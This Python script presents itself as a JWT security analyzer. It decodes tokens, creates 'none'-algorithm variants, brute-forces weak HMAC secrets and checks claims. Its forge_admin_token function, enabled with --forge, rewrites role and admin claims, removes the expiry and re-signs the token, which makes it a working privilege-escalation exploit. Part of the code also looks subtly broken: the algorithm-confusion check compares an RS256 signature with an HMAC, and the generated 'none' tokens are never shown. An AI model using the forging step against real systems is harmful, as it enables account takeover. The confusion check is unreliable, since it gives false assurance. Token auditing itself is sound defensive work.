#!/usr/bin/env python3
"""
JWT security analyzer.

Checks a JWT token for common vulnerabilities:
  - Algorithm confusion (RS256 → HS256 with public key as secret)
  - 'none' algorithm acceptance
  - Weak HMAC secrets (dictionary attack)
  - Dangerous claims (overly broad aud, missing exp, far-future exp)
  - Unencrypted sensitive-looking claims

Usage:
    python analyzer.py <token>
    python analyzer.py <token> --wordlist secrets.txt
    python analyzer.py <token> --pubkey server_public.pem  # alg confusion test
"""

import argparse
import base64
import hashlib
import hmac
import json
import sys
import time
from pathlib import Path

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    RED = Fore.RED
    YELLOW = Fore.YELLOW
    GREEN = Fore.GREEN
    RESET = Style.RESET_ALL
except ImportError:
    RED = YELLOW = GREEN = RESET = ""

WEAK_SECRETS = [
    "secret", "password", "123456", "test", "changeme",
    "supersecret", "mysecret", "jwt_secret", "your-256-bit-secret",
    "your-secret-key", "", "null", "undefined", "dev", "development",
]

SENSITIVE_CLAIM_PATTERNS = ["pass", "pwd", "secret", "key", "token", "credit", "ssn", "dob"]


def b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def parse_token(token: str) -> tuple[dict, dict, str, str, str]:
    parts = token.strip().split(".")
    if len(parts) != 3:
        print(f"{RED}[-] Not a valid JWT (expected 3 parts){RESET}")
        sys.exit(1)
    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    return header, payload, parts[0], parts[1], parts[2]


def check_none_alg(header_b64: str, payload_b64: str) -> list[str]:
    findings = []
    for alg_value in ["none", "None", "NONE", "nOnE"]:
        fake_header = json.dumps({"alg": alg_value, "typ": "JWT"}, separators=(",", ":"))
        fake_token = f"{b64url_encode(fake_header.encode())}.{payload_b64}."
        findings.append(f"'none' alg token (variant: {repr(alg_value)}): {fake_token[:80]}...")
    return findings


def check_weak_secret(header_b64: str, payload_b64: str, signature: str,
                      wordlist: list[str]) -> str | None:
    signing_input = f"{header_b64}.{payload_b64}".encode()
    for secret in wordlist:
        expected = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
        expected_b64 = b64url_encode(expected)
        if expected_b64 == signature:
            return secret
    return None


def check_alg_confusion(header_b64: str, payload_b64: str, signature: str, pubkey_pem: str) -> bool:
    """
    Algorithm confusion: if the server uses RS256 but accepts HS256,
    we can forge tokens by signing with the public key as the HMAC secret.
    """
    signing_input = f"{header_b64}.{payload_b64}".encode()
    # Use raw PEM bytes as HMAC secret
    secret = pubkey_pem.encode() if isinstance(pubkey_pem, str) else pubkey_pem
    expected = hmac.new(secret, signing_input, hashlib.sha256).digest()
    return b64url_encode(expected) == signature


def check_claims(payload: dict) -> list[str]:
    issues = []
    now = int(time.time())

    if "exp" not in payload:
        issues.append("Missing 'exp' claim — token never expires")
    elif payload["exp"] - now > 86400 * 30:
        days = (payload["exp"] - now) // 86400
        issues.append(f"Token expires in {days} days — unusually long lifetime")
    elif payload["exp"] < now:
        issues.append(f"Token is EXPIRED (exp={payload['exp']}, now={now})")

    if "aud" not in payload:
        issues.append("Missing 'aud' claim — token accepted by any audience")

    if "iat" not in payload:
        issues.append("Missing 'iat' claim")

    for key in payload:
        for pattern in SENSITIVE_CLAIM_PATTERNS:
            if pattern in key.lower():
                issues.append(f"Potentially sensitive claim in unencrypted payload: '{key}' = {repr(str(payload[key])[:40])}")

    return issues


def forge_admin_token(header: dict, payload: dict, secret: str) -> str:
    """Forge a token with elevated privileges using a known secret."""
    new_payload = dict(payload)
    for key in ("role", "roles", "is_admin", "admin", "scope", "permission"):
        if key in new_payload:
            new_payload[key] = "admin" if key in ("role", "scope", "permission") else True

    new_payload.pop("exp", None)  # remove expiry

    h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = b64url_encode(json.dumps(new_payload, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{b64url_encode(sig)}"


def main():
    ap = argparse.ArgumentParser(description="JWT security analyzer")
    ap.add_argument("token", help="JWT token string")
    ap.add_argument("--wordlist", help="Secret wordlist for HMAC brute-force")
    ap.add_argument("--pubkey", help="PEM public key for algorithm confusion test")
    ap.add_argument("--forge", action="store_true", help="If weak secret found, output forged admin token")
    args = ap.parse_args()

    token = args.token
    header, payload, h64, p64, sig = parse_token(token)

    print("=" * 60)
    print(f"Header:  {json.dumps(header, indent=2)}")
    print(f"Payload: {json.dumps(payload, indent=2)}")
    print("=" * 60)

    alg = header.get("alg", "").upper()
    print(f"\n[*] Algorithm: {alg}")

    findings = []

    # None algorithm
    if alg in ("HS256", "HS384", "HS512", "RS256", "RS384", "RS512"):
        none_tokens = check_none_alg(h64, p64)
        findings.append(("INFO", "Generated 'none' alg variants (test if server accepts them)"))

    # Weak secret
    wordlist = WEAK_SECRETS[:]
    if args.wordlist:
        wordlist += Path(args.wordlist).read_text().splitlines()

    if alg.startswith("HS"):
        print(f"[*] Brute-forcing HMAC secret ({len(wordlist)} candidates)...")
        found_secret = check_weak_secret(h64, p64, sig, wordlist)
        if found_secret:
            findings.append(("CRITICAL", f"Weak secret found: {repr(found_secret)}"))
            if args.forge:
                forged = forge_admin_token(header, payload, found_secret)
                findings.append(("INFO", f"Forged admin token: {forged}"))
        else:
            findings.append(("OK", "Secret not in wordlist"))

    # Algorithm confusion
    if alg.startswith("RS") and args.pubkey:
        pubkey_pem = Path(args.pubkey).read_text()
        if check_alg_confusion(h64, p64, sig, pubkey_pem):
            findings.append(("CRITICAL", "Algorithm confusion: HS256 signature valid with public key as secret"))

    # Claim analysis
    for issue in check_claims(payload):
        findings.append(("WARN", issue))

    print("\n--- Findings ---")
    for severity, msg in findings:
        color = RED if severity == "CRITICAL" else YELLOW if severity == "WARN" else ""
        print(f"  [{severity}] {color}{msg}{RESET}")

    print()


if __name__ == "__main__":
    main()
